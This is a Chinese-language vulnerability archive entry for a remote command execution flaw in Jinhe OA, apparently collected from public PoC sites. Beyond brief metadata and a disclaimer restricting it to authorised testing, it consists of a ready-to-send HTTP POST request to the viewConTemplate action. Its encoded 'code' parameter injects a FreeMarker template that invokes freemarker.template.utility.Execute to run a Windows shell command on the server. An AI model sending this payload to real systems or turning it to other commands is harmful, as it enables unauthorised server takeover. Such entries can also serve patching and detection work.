---
title: 金和OA portalwb-con-template-viewcontemplate 远程命令执行
cve: ''
severity: 高危
type: 远程命令执行
vendor: 金和
product: 金和OA
published: '2024-03-13'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-6410.html
biupoc_url: https://poc.biu.life/ti/NbzKlVN2YUF6mnjWC2XSZJJafWq45gEBDJGK6vpUSHjKThuGX1Dun__mWb_emJSFFtiJOjGWJIn7-k42YReWM1_zebrm6JU0S2yhvZIb0oHlbDyr
references:
- https://www.ddpoc.com/DVB-2024-6410.html
---

# 金和OA portalwb-con-template-viewcontemplate 远程命令执行

> 数据来源：[BiuPoC](https://poc.biu.life/ti/NbzKlVN2YUF6mnjWC2XSZJJafWq45gEBDJGK6vpUSHjKThuGX1Dun__mWb_emJSFFtiJOjGWJIn7-k42YReWM1_zebrm6JU0S2yhvZIb0oHlbDyr) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：远程命令执行
- **影响产品**：金和OA
- **收录日期**：2024-03-13
- **PoC 状态**：Public

## 描述

金和OA portalwb-con-template-viewcontemplate 远程命令执行

## PoC

```http
POST /jc6/platform/portalwb/portalwb-con-template!viewConTemplate.action HTTP/1.1
Content-Type: application/x-www-form-urlencoded

moduId=1&code=%253Cclob%253E%2524%257B%2522freemarker.template.utility.Execute%2522%253Fnew%28%29%28%2522cmd+/c+set+/a+44255*40057%2522%29%257D%253C%252Fclob%253E&uuid=1
```

独立文件：[`pocs/2024/2024_金和oa-portalwb-con-template-viewcontemplate-远程命令执行.http`](../../pocs/2024/2024_金和oa-portalwb-con-template-viewcontemplate-远程命令执行.http)


## 参考链接

- https://www.ddpoc.com/DVB-2024-6410.html
